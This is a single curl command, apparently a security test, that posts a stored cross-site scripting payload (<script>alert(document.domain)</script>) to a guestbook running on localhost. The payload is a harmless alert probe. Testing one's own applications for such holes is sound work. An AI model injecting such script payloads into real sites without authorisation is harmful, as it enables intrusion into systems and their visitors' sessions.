curl -s -o /dev/null -d name=tester --data-urlencode "text=<script>alert(document.domain)</script>" http://127.0.0.1:8080/guestbook
